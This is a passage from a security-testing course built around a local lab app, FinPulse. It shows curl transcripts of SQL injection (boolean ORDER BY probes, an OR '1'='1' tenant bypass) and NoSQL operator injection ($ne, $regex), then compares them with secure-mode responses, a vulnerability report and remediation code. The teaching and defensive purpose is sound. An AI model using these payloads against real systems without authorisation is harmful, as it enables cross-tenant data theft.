  --data-urlencode "order=asc" --data-urlencode "limit=5" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=1 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=2 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9001 9002 9003 9004 9005"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "sort=nonexistent" \
  -H "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: no such column: nonexistent",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' ORDER BY none
xistent desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "limit=abc" -H \
  "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: no such column: abc",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' ORDER BY crea
tedAt desc LIMIT abc OFFSET 1"
}
```

- `sort=amount&order=asc`: the first five transactions are the largest payments (negative amounts): 9018, 9006, 9014, 9002, 9010.
- `sort=(CASE WHEN 1=1 THEN amount ELSE id END)`: the **same** order. The true condition picked the `amount` column.
- `sort=(CASE WHEN 1=2 THEN amount ELSE id END)`: the order becomes 9001, 9002, 9003, 9004, 9005, i.e. by `id`. The order changes **only** because of the condition: this is boolean injection in `ORDER BY`, demonstrated without a single quote.
- `sort=nonexistent`: `500` with `no such column: nonexistent`, and the `sql` field shows the whole query again.
- `limit=abc`: `500` with `no such column: abc`. For SQL, `abc` without quotes is an identifier, so the numeric context also accepts expressions. Notice `OFFSET 1` too: when the calculation `(page-1)*limit` yields `NaN`, the vulnerable code puts the raw value of `page` into the query, a second injection path in the same place.

The same requests in secure mode:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "sort=amount" \
  --data-urlencode "order=asc" --data-urlencode "limit=5" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=1 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=2 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "sort=nonexistent" \
  -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "limit=abc" -H \
  "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "limit must be an integer 1-100"
}
```

- Legitimate sorting works identically. Any value outside the allowlist (`id`, `createdAt`, `amount`, `status`, `counterparty`) receives `400 Invalid sort column`; `limit=abc` receives `400 limit must be an integer 1-100`.
:::

> 💡 Did you know? Detection through `CASE WHEN` in `ORDER BY` is one of the techniques described in OWASP WSTG-INPV-05 precisely because it works even when the application shows no errors. For a tester it is perfect: it reads no data, changes nothing and produces visual evidence (the order of the list) that anyone in the team can understand.

![Fig. 8 — Differential analysis: same parameter, different probes, different signals](/images/sessions/security-testing-owasp/sec_s5_en/fig08_differential.png)
<span class="image-caption">**Fig. 8** — Differential analysis: same parameter, different probes, different signals:</span>

- Horizontally, the probes sent in `status`; vertically, the `total` in the response, coloured by status code.
- In **vulnerable**: baseline 12, `'` → error, `''` → 0, `AND '1'='1` → 12, `AND '1'='2` → 0, `OR '1'='1` → 30.
- In **secure**: baseline 12, every probe → `400`, never more than 12 results.
- The chart is exactly what you put in a vulnerability report or a team presentation: a response pattern that **cannot** be explained if the input were treated as text.
- **The takeaway:** a single request is an anecdote; a table of probes with their responses is evidence.

### 3.6 The report

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-501 – SQL Injection in the `status`, `search`, `sort`, `order`, `page` and `limit` parameters of `GET /api/v1/transactions`; an analyst reads the transactions of all tenants**

| Field | Value |
|---|---|
| Classification | OWASP A03:2021 / A05:2025 Injection · CWE-89 Improper Neutralization of Special Elements used in an SQL Command · WSTG-INPV-05 · A01 impact (cross-tenant access) · additionally CWE-209 (the query and the SQL error in the response) |
| Severity | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Proposed priority | P1 – other customers' financial data, exploitable with a single parameter |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000`; curl 8.x, jq 1.7 |
| Account used | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Steps to reproduce:**

1. Log in as Alice and keep the token (`POST /api/v1/auth/login`).
2. Send `GET /api/v1/transactions?status=completed`: 12 results, all `t-alpha` (baseline).
3. Send `status=completed'` (URL-encoded `completed%27`): `500` with `SQLITE_ERROR: unrecognized token` and the complete query in the `sql` field.
4. Send `status=completed' AND '1'='1` and then `status=completed' AND '1'='2`: 12 and 0 results respectively.
5. Send `status=x' OR '1'='1` with `limit=100`: 30 results, including Org Beta's transactions 9021–9030.
6. Send `sort=(CASE WHEN 1=1 THEN amount ELSE id END)` and `sort=(CASE WHEN 1=2 THEN amount ELSE id END)`: the order of the results changes with the condition.

**Expected result:** invalid values for `status`, `sort`, `order`, `limit`, `page` are rejected with `400`; `search` is treated as text; the response never contains rows of another tenant, database messages or the query text.

**Actual result:** all six parameters are concatenated into the query. The query logic can be controlled (boolean contrast, conditional `ORDER BY`) and the tenant filter is cancelled (evidence: the transcripts in 3.2–3.5).

**Impact:** any authenticated user, including a `viewer`, can read every transaction of every FinPulse customer (amounts, counterparties, descriptions). On an engine that allows stacked statements or system functions, the same vulnerability could also allow data modification; the test deliberately stopped at the read proof.

**Remediation recommendation:**
1. Parameterised queries for every value (`tenantId`, `search`, `status`, `limit`, `offset`).
2. `ORDER BY` built from a column allowlist and an `ASC`/`DESC` direction chosen by the server.
3. Type and range validation: `status` enum, `limit` integer 1–100, `page` positive integer, `search` at most 100 characters, repeated parameters rejected.
4. Generic errors (`400`/`500` with a `correlationId`), without the database message and without the query (Session 2).
5. Defence in depth for tenant isolation: Row-Level Security or a database account without access to other tenants' data.

**Retest:** in `FINPULSE_MODE=secure`, every probe receives `400` with generic messages, `search` with a quote returns `200` with zero results, no request returns `t-beta` rows; the `injection.spec.ts` tests pass in the `secure` project → **fixed (verified)** (the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

> 💡 Did you know? The vector uses `VI:N` because we demonstrated only reading. If an authorised penetration tester showed they could also modify data (for example, on PostgreSQL with stacked statements), the vector would become `VI:H` and the score would rise. Stick to what you demonstrated, and state explicitly under impact what you did not try and why.

::: danger ⚖️ Authorised environments only
You stopped at the minimal proof: one row of another tenant. You did not try `UNION SELECT` on the users table, you did not read passwords, you did not change anything. That is the rule on a real project too: **proof, not exploitation**. If the team asks for a broader demonstration, it is done by a penetration tester, with written consent, on a copy of the data.
:::

## Chapter 4: Fixing SQL Injection — What Works and What Only Seems to Work 🛠️

::: info 🧠 Perspective
The tester does not write the fix, but must be able to **evaluate** it. When the ticket comes back marked "fixed", the question is not "does my payload still work?" but "can **any** payload still work in this context?". You answer it by reading the diff (code review) and by running the whole probe matrix again, not just the request from the report.
:::

### 4.1 The parameterised query, step by step

![Fig. 9 — The parameterised query: the structure is compiled separately from the values](/images/sessions/security-testing-owasp/sec_s5_en/fig09_parameterized.png)
<span class="image-caption">**Fig. 9** — The parameterised query: the structure is compiled separately from the values:</span>

- **(1)** The application sends the engine the **template** with placeholders: `… WHERE tenantId = ? AND description LIKE ? AND status = ?`.
- **(2)** The engine parses it and builds the execution plan. At this point the structure is fixed: three comparisons joined by `AND`.
- **(3)** The application **binds** the values: `t-alpha`, `%Stripe%`, `x' OR '1'='1`.
- **(4)** The values are used only as data: the engine looks for a transaction whose status is literally the string `x' OR '1'='1` and finds none.
- **The takeaway:** no value, however "dangerous", can change the structure any more, because the structure was decided before the value existed.

The secure code in the lab does exactly that:

```javascript
// SECURE: type validation, allowlists, bound parameters
if (status !== '' && !STATUS_ENUM.includes(status)) return badRequest(res, 'Invalid status');
if (!SORT_ALLOWLIST.includes(sort)) return badRequest(res, 'Invalid sort column');
if (!['asc', 'desc'].includes(String(order).toLowerCase())) return badRequest(res, 'Invalid sort order');
if (!/^\d{1,3}$/.test(limit) || Number(limit) < 1 || Number(limit) > 100) return badRequest(res, 'limit must be an integer 1-100');
const params = [tenant, `%${search}%`];
let where = 'WHERE tenantId = ? AND description LIKE ?';
if (status !== '') { where += ' AND status = ?'; params.push(status); }
const items = db.all(
  `SELECT ${TX_COLUMNS} FROM transactions ${where} ORDER BY ${sort} ${order.toLowerCase() === 'asc' ? 'ASC' : 'DESC'} LIMIT ? OFFSET ?`,
  params.concat([Number(limit), (Number(page) - 1) * Number(limit)]),
);
```

In code review you check three things: (1) the SQL text no longer contains **any** value from the request apart from `sort`, and `sort` has passed the allowlist right before; (2) the direction is chosen by the server (`'ASC'`/`'DESC'`), not copied; (3) `limit` and `offset` are bound as numbers. The `%` around `search` is part of the value, not of the structure: that is fine.

### 4.2 The same rule, in the languages you use

| Language / library | Safe variant | Trap to look for in review |
|---|---|---|
| Node.js `pg` | `pool.query('… WHERE id = $1', [id])` | `pool.query('… WHERE id = ' + id)` or a template literal with `${id}` |
| Node.js Sequelize / Knex | `Model.findAll({ where })`, `knex.raw('… = ?', [v])` | `sequelize.query('…' + v)`, `knex.raw()` with `${v}` in the text, `Sequelize.literal(v)` |
| Prisma | `prisma.$queryRaw` used as a tagged template (values become parameters) | `prisma.$queryRawUnsafe('… ' + id)` |
| Java JDBC | `PreparedStatement ps = c.prepareStatement("… WHERE id = ?"); ps.setLong(1, id);` | `Statement.executeQuery("… " + id)` |
| Java JPA / Hibernate | `em.createQuery("… WHERE c.email = :e").setParameter("e", e)` | concatenated HQL/JPQL: `"… WHERE c.email = '" + e + "'"` |
| Python `sqlite3` / `psycopg` | `cur.execute("… WHERE id = ?", (id,))` / `%s` with a tuple | `cur.execute(f"… {id}")`, `"…" % id` |
| Python Django | `Model.objects.filter(email=e)`, `.raw("… %s", [e])` | `.raw(f"…{e}")`, `.extra(where=[…])` with pasted values |

> 💡 Did you know? In Python, `cur.execute("… WHERE id = %s" % id)` and `cur.execute("… WHERE id = %s", (id,))` look almost the same, but the first is concatenation (the `%` operator applied to the string) and the second is parameterisation (the function's second argument). In review, look for the **comma**.

### 4.3 The contexts that cannot be parameterised: allowlists

Placeholders bind **values**, not **identifiers**. For `ORDER BY`, table names or the list of exported columns, the only correct solution is a fixed server-side mapping from what the client may ask for to what goes into the SQL:

```javascript
const SORT_COLUMNS = { date: 'createdAt', amount: 'amount', status: 'status', counterparty: 'counterparty', id: 'id' };
const col = SORT_COLUMNS[req.query.sort ?? 'date'];
if (!col) return badRequest(res, 'Invalid sort column');
const dir = String(req.query.order ?? 'desc').toLowerCase() === 'asc' ? 'ASC' : 'DESC';
const sql = `SELECT … FROM transactions WHERE tenantId = ? ORDER BY ${col} ${dir} LIMIT ? OFFSET ?`;
```

The value that reaches the text **always** comes from the server's mapping, never from the request. Notice that the lab's variant uses `sort` directly after the `SORT_ALLOWLIST.includes(sort)` check: it is equivalent, but the mapping has one advantage (the public field names can differ from the column names, so the database schema is not exposed).

### 4.4 "Fixes" that are not fixes

![Fig. 10 — Defence layers: what stops injection and what only makes it harder](/images/sessions/security-testing-owasp/sec_s5_en/fig10_defense_layers.png)
<span class="image-caption">**Fig. 10** — Defence layers: what stops injection and what only makes it harder:</span>

- **The green layers remove the cause:** parameterised queries, an identifier allowlist, type and range validation.
- **The blue layers limit the impact:** a least-privilege database account (no `DROP`, no access to other schemas), Row-Level Security for tenants, generic errors that do not help the attacker.
- **The grey layers detect or slow down:** WAF, monitoring, alerts on high `500` rates. Useful, but bypassable.
- **The red layer is an illusion:** manual escaping and keyword blocklists (`OR`, `SELECT`, `--`).
- **The takeaway:** when the ticket comes back with a fix made only of grey or red layers, you reopen it, with the explanation from the table below.

| Proposed "fix" | Why it is not enough | How you demonstrate it as a tester |
|---|---|---|
| `status.replace(/'/g, '')` | The contexts without quotes stay open (`ORDER BY`, `LIMIT`); it breaks legitimate data (`O'Brien`) | the `CASE WHEN` probe in `sort`, `limit=abc` |
| Escaping the quote as `\'` | Depends on the engine and the character set; in SQLite `\` is not an escape character | `''` versus `\'` on the real engine |
| Blocklist of `OR`, `SELECT`, `--` | Bypassed with `\|\|`, `CASE`, `/**/` comments, upper case, encoding | an equivalent probe without the blocked words |
| Front-end-only validation (dropdown) | The client controls the request (boundary TB1, Session 1) | the same request directly with `curl` |
| Hiding errors (`200` with an empty list) | The boolean injection remains; only detection gets harder | the contrast `AND '1'='1` / `AND '1'='2` |
| A WAF rule | Bypassable and configuration-dependent; it does not fix the code | a rewritten probe (`OR 2>1`) on the test environment with the WAF |
| "We use an ORM, so we are protected" | Only the ORM's standard API is protected; raw queries are not | searching the code for `query(`, `raw(`, `literal(` |

![Photo 2 — Kitchen sieves](/images/sessions/security-testing-owasp/photos/sec_s5_sieves.jpg)
<span class="image-caption">**Photo 2** — Kitchen sieves. A blocklist is a sieve: it stops the big pieces you anticipated but lets through everything smaller than its mesh. An allowlist is a closed container with a single opening, in the exact shape of what you expect. Source: Vis M, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Kitchen_sieves.jpg).</span>

### 4.5 The principle of least privilege for the database account

Even after the fix, the question "what could have happened?" remains relevant for severity and for defence in depth. The account the application uses to connect to the database should be able to do **only** what the application does: `SELECT`/`INSERT`/`UPDATE` on its own tables, no `DROP`, no `CREATE`, no access to other databases, no system functions (`COPY … PROGRAM` in PostgreSQL, `xp_cmdshell` in SQL Server, `LOAD_FILE` in MySQL). As a tester you ask the team for this information (you do not test it by attacking) and note it in the report: it makes the difference between "reading data" and "taking over the server".

### 4.6 The complete retest

A correct retest has three parts:

1. **The probe matrix** on **every** parameter, not only the one in the report (Chapter 8 automates it with a table-driven fuzzer).
2. **Legitimate functionality:** the baseline from 3.1 must give exactly the same results. A fix that breaks sorting will be "repaired" later, usually in a hurry and wrongly again.
3. **Legitimate data with special characters:** a search for `O'Brien`, `50%`, `a_b`, `Ș` and diacritics must work. In `LIKE`, `%` and `_` are metacharacters: a search for `50%` that returns "everything" is not an injection (the structure does not change), but it is a functional bug to report separately (missing `ESCAPE '\'` handling for `LIKE`).

![Photo 3 — A wooden composing stick, used for setting type by hand](/images/sessions/security-testing-owasp/photos/sec_s5_composing.jpg)
<span class="image-caption">**Photo 3** — A wooden composing stick, used by printers to set type by hand. The length of the line is fixed before a single letter is placed; the compositor only fills the slots. A parameterised query works the same way: the shape is set by the programmer and the user's values only occupy the reserved slots. Source: Edinburgh City of Print, Wikimedia Commons, licence CC BY 2.0 (https://commons.wikimedia.org/wiki/File:Wooden_composing_stick.jpg).</span>

::: warning 🕵️ Tester's Eye: Read the diff, not just the description
When a developer writes "added validation", open the pull request and look for three signs: (1) whether the SQL text still contains `${…}`, `+ variable +` or f-strings with values from the request; (2) whether the allowlist is applied **before** the text is built, on every code path (including the CSV export that reuses the same function); (3) whether there is a new automated test. A review comment such as "`order` still goes straight into `ORDER BY` on line 142" is worth more than ten manual retests.
:::

## Chapter 5: NoSQL Injection — When JSON Becomes the Query 🍃

::: info 🧠 Perspective
"We don't use SQL, so we don't have SQL Injection" is true but irrelevant. Document databases (MongoDB, CouchDB, Firestore, Elasticsearch) do not receive a query text but an **object**. And modern APIs receive objects too: JSON bodies. If the application puts the object received from the client straight into the database filter, the client no longer sends a **value** to search for but an entire **query**. You do not have to close any quote: sending `{"$ne": null}` instead of a string is enough.
:::

### 5.1 What changes compared with SQL

In SQL the boundary between code and data is a matter of **syntax**: the quote closes the string and the rest becomes code. In MongoDB the boundary is a matter of **type**. A filter like this one:

```javascript
// VULNERABLE (the classic pattern in Node.js + MongoDB applications)
const user = await db.collection('users').findOne({
  email: req.body.email,
  password: req.body.password,
});
```

works correctly as long as `req.body.email` and `req.body.password` are **strings**. But JSON also allows objects. If the attacker sends `"password": {"$ne": null}`, the filter becomes "the password is not null", which is true for every user who has a password. Nothing was "broken" at the syntax level: the application received exactly the structure the engine asked for, except that the structure was chosen by the client.

The NoSQL Injection family has three forms you must recognise:

| Form | Example probe | What it proves | Where you meet it |
|---|---|---|---|
| **Operator injection** | `{"email": {"$ne": null}}`, `{"$gt": ""}`, `{"$in": [...]}` | the filter accepts operators, not just values | JSON bodies, query strings parsed into objects (`email[$ne]=`) |
| **Injected fields** | `{"tier": "gold"}`, `{"$or": [{}]}` | the client chooses **what** to filter on | any endpoint that passes the whole body to `find()` |
| **Server-side JavaScript** | `{"$where": "…"}`, `$function`, `mapReduce` | the engine evaluates code sent by the client | MongoDB with server-side JavaScript enabled; old applications |

> 💡 Did you know? In Express, a query string such as `?email[$ne]=x` used to be turned automatically into the object `{ email: { $ne: 'x' } }` by the "extended" parser (the `qs` library), the default in Express 4. Express 5 changed the default parser to "simple", precisely because so many applications were vulnerable without knowing it. As a tester, try both forms: JSON in the body and square brackets in the URL.

### 5.2 Lab: the customer search

The `POST /api/v1/customers/search` endpoint receives an e-mail address and returns the customer with that address. In vulnerable mode the lab uses a small engine compatible with MongoDB operators (`lab/src/minimongo.js`: `$eq`, `$ne`, `$gt`, `$regex`, `$in`, `$or` etc.; `$where` is refused, the lab does not evaluate code). The vulnerable route has a single important line:

```javascript
const items = minimongo.find(state.customers, b); // VULNERABLE: client object used as the query (and no tenant filter)
```

The request body (`b`) **is** the query. Note the comment as well: the tenant filter is missing too. Your probes will show both problems.

::: info 🧪 FinPulse Lab: NoSQL operator injection, vulnerable mode
Each request saves the response to `/tmp/fp.json`, and the `jq` filter in the `F` variable prints `id tenantId email` compactly for each customer (or the error):

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} else {total, items: [.items[] | "\(.id) \(.tenantId) \(.email)"]} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":"billing@contoso.example"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 1,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$ne":null}}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 8,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-a-02 t-alpha ap@northwind.example",
    "cus-a-03 t-alpha finance@adventure-works.example",
    "cus-a-04 t-alpha accounts@tailspin.example",
    "cus-a-05 t-alpha plati@wideworld.example",
    "cus-b-01 t-beta billing@fabrikam.example",
    "cus-b-02 t-beta ap@litware.example",
    "cus-b-03 t-beta finance@proseware.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$regex":"^b"}}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 2,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-b-01 t-beta billing@fabrikam.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"tier":"gold"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 3,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example",
    "cus-a-05 t-alpha plati@wideworld.example",
    "cus-b-01 t-beta billing@fabrikam.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"$where":"true"}'
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "Unsupported operator $where"
}
```

What you read in the transcript:

- **Baseline:** `{"email":"billing@contoso.example"}` returns exactly one customer, `cus-a-01` from Org Alpha. The legitimate functionality looks correct, so an ordinary functional test would pass.
- **`{"$ne": null}`:** 8 customers, including `cus-b-01`…`cus-b-03` from **Org Beta**. The operator was accepted, and the missing tenant filter turns the injection into a cross-customer leak.
- **`{"$regex": "^b"}`:** 2 customers, those whose e-mails start with `b`. This is a **boolean oracle**: by changing the prefix (`^bi`, `^bil`…), an attacker could rebuild any value character by character, even if the response did not display it. You stop at the proof: two different responses for two expressions.
- **`{"tier": "gold"}`:** 3 customers, including one from Beta. No operator was even needed: the client chose **another field** to filter on than the intended one. It is the NoSQL variant of the "mass assignment" from Session 4, applied to the query.
- **`{"$where": "true"}`:** `500` with the engine's message, `Unsupported operator $where`. The lab refuses to evaluate code, but the internal message (and, in the full body, a `stack` field) reaches the client: a second finding, CWE-209, which you know from Session 2.
:::

> 💡 Did you know? On a real MongoDB, `$where` receives a JavaScript expression evaluated on the server for each document. The classic blind-detection probe is an expression that delays the response, which is why MongoDB allows server-side JavaScript to be disabled completely (`security.javascriptEnabled: false`). Ask the team whether the option is set: it is a configuration question (A05:2021 / A02:2025), not a test to run in production.

![Fig. 11 — NoSQL operator injection: the client's object becomes the database filter](/images/sessions/security-testing-owasp/sec_s5_en/fig11_nosql_operator.png)
<span class="image-caption">**Fig. 11** — NoSQL operator injection: the client's object becomes the database filter:</span>

- **Left:** the legitimate request, `{"email": "billing@contoso.example"}`. The value is a string, so the engine performs an equality comparison: one result.
- **Right:** the modified request, `{"email": {"$ne": null}}`. The value is an **object** with a key starting with `$`, and the engine interprets it as an operator: every document.
- **Bottom:** the missing checkpoint, type validation. Had the server required "a string of 1 to 254 characters", the second request would have received `400` before touching the database.
- **The takeaway:** in NoSQL you do not look for special characters but for unexpected **types**: objects, arrays, numbers, `null`, keys starting with `$`.

### 5.3 The same probes in secure mode

The secure route validates the body with a `zod` schema that accepts **a single field, of type string**, and then filters explicitly by tenant:

```javascript
const CustomerSearch = z.object({ email: z.string().min(1).max(254) });
// …
const parsed = CustomerSearch.safeParse(b);
if (!parsed.success) return badRequest(res, 'email must be a string');
const email = parsed.data.email.toLowerCase();
const items = state.customers.filter((c) => c.tenantId === req.user.tenantId && c.email.toLowerCase() === email);
```

::: info 🧪 FinPulse Lab: NoSQL, secure mode
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} else {total, items: [.items[] | "\(.id) \(.tenantId) \(.email)"]} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":"billing@contoso.example"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 1,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$ne":null}}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":{"$regex":"^b"}}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"tier":"gold"}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"$where":"true"}'
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "email must be a string"
}
```

- The legitimate request gives the same result as in vulnerable mode: `cus-a-01`. The fix did not break anything.
- Every other request receives `400 email must be a string`. Including `{"tier":"gold"}`: the mandatory `email` field is missing, so the schema rejects the body. The message is generic and identical for every form of attack, so it does not help an attacker learn what "almost worked".
- There is no `500` any more: the `$where` operator does not even reach the engine.

Notice the **two** layers of the fix: type validation stops the injection, and the `tenantId === req.user.tenantId` filter guarantees isolation even if, one day, someone relaxes the schema. Report them separately in the recommendation, because they can be fixed (and regress) separately.
:::

![Photo 4 — MongoDB headquarters in New York, at night](/images/sessions/security-testing-owasp/photos/sec_s5_mongodb.jpg)
<span class="image-caption">**Photo 4** — MongoDB headquarters in New York, at night. The database is not vulnerable in itself: MongoDB does exactly what it is asked. The vulnerability lies in the application that passes on, unfiltered, what the client asked for. Source: Grendelkhan, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:MongoDB_headquarters_at_night.jpg).</span>

### 5.4 How to test NoSQL Injection on any API

The detection method from Chapter 2 stays the same; only the probes change. For **every** string field in a JSON body (and every URL parameter):

1. **Baseline:** the legitimate value; note the status and the number of results.
2. **Change the type:** `null`, `123`, `true`, `[]`, `["value"]`, `{}`. A correct API answers `400`. A `200` with a different number of results or a `500` deserves investigation.
3. **Comparison operators:** `{"$ne": null}`, `{"$gt": ""}`, `{"$exists": true}`. If the number of results grows, the operator was interpreted.
4. **Boolean contrast:** `{"$regex": "^a"}` versus `{"$regex": "^zzzz"}`. Two different responses = control over the logic.
5. **Foreign fields:** add a field the UI does not send (`tier`, `role`, `tenantId`) or root-level operators (`{"$or": [{}]}`).
6. **The URL form:** `?email[$ne]=x`, `?email[$regex]=^b`, for servers that parse the query string into objects.
